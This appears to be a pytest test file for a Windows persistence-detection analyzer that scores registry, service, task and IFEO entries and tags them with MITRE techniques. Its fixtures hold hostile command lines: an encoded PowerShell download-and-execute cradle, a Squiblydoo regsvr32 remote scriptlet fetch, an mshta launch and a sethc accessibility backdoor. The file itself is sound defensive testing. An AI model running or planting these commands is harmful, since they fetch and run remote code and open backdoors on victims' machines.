import base64

import pytest

from phunter.analyzer import analyze, analyze_entry, looks_random
from phunter.demo import demo_entries
from phunter.models import Entry, severity_for
from phunter import pathutils as pu

MS_SIG = {"status": "Valid", "signer": "CN=Microsoft Windows, O=Microsoft Corporation"}


def run_key(cmd, **extra):
    return Entry("run_key", r"HKCU\...\Run", "teste", cmd, extra)


def test_encoded_powershell_is_decoded_and_critical():
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    f = analyze_entry(run_key(f"powershell -w hidden -enc {enc}"))
    assert f.severity == "critica"
    assert any("DownloadString" in r for r in f.reasons)
    assert "T1027" in f.mitre and "T1105" in f.mitre


def test_system_service_is_clean():
    e = Entry("service", "svc", "Spooler", r"C:\Windows\System32\spoolsv.exe",
              {"exists": True, "signature": MS_SIG})
    f = analyze_entry(e)
    assert f.score == 0 and f.severity == "info"


def test_masquerading_svchost_outside_system32():
    f = analyze_entry(Entry("service", "svc", "x", r"C:\Users\Public\svchost.exe"))
    assert "T1036.005" in f.mitre
    assert f.score >= 50


def test_signed_app_in_appdata_is_low():
    f = analyze_entry(run_key(r'"C:\Users\a\AppData\Local\Microsoft\OneDrive\OneDrive.exe"',
                              signature={"status": "Valid", "signer": "CN=Microsoft Corporation"}))
    assert f.severity == "baixa"


def test_signed_lolbin_does_not_whitewash_payload():
    f = analyze_entry(Entry("scheduled_task", "\\", "t",
                            r'mshta.exe "C:\Users\a\AppData\Local\Temp\x.hta"', {"signature": MS_SIG}))
    assert any("[+30] Executa a partir" in r for r in f.reasons)


def test_ifeo_accessibility_backdoor():
    f = analyze_entry(Entry("ifeo", "ifeo", "sethc.exe", r"C:\Windows\System32\cmd.exe"))
    assert "T1546.008" in f.mitre and f.severity == "critica"


@pytest.mark.parametrize("cmd,expected", [
    ("explorer.exe", 0),
    (r"explorer.exe, C:\Users\Public\evil.exe", 60),
])
def test_winlogon_shell(cmd, expected):
    f = analyze_entry(Entry("winlogon", "wl", "Shell", cmd))
    assert (f.score >= expected) if expected else f.score == 0


def test_squiblydoo():
    f = analyze_entry(run_key("regsvr32 /s /n /u /i:http://203.0.113.1/x.sct scrobj.dll"))
    assert any("Squiblydoo" in r for r in f.reasons)


def test_unquoted_service_path():
    f = analyze_entry(Entry("service", "svc", "v", r"C:\Program Files\My App\svc.exe"))
    assert "T1574.009" in f.mitre


def test_new_entry_bonus():
    e = run_key(r"C:\Tools\app.exe")
    assert analyze_entry(e, is_new=True).score == analyze_entry(e).score + 20


def test_score_is_capped():
    assert all(0 <= f.score <= 100 for f in analyze(demo_entries()))


@pytest.mark.parametrize("name,expected", [
    ("xk7qzpw", True), ("qzx8k2mfp1t9", True),
    ("onedrive", False), ("googleupdate", False), ("securityhealthsystray", False),
])
def test_looks_random(name, expected):
    assert looks_random(name) is expected


def test_severity_thresholds():
    assert [severity_for(s) for s in (0, 1, 25, 50, 80)] == ["info", "baixa", "media", "alta", "critica"]


def test_extract_image_variants():
    assert pu.extract_image(r'"C:\Program Files\A\b.exe" -x') == r"C:\Program Files\A\b.exe"
    assert pu.extract_image(r"C:\Windows\system32\svchost.exe -k netsvcs") == r"C:\Windows\system32\svchost.exe"
    assert pu.normalize(r"\??\C:\x\y.sys") == r"c:\x\y.sys"
    assert pu.normalize(r"\SystemRoot\System32\drivers\a.sys") == r"c:\windows\System32\drivers\a.sys".lower()


def test_powershell_string_quirk_is_normalized():
    from phunter.collectors._ps import as_str
    assert as_str({"value": r"C:\x.lnk", "PSPath": "..."}) == r"C:\x.lnk"
    assert as_str(r"C:\y.lnk") == r"C:\y.lnk"
    assert as_str(None) == ""
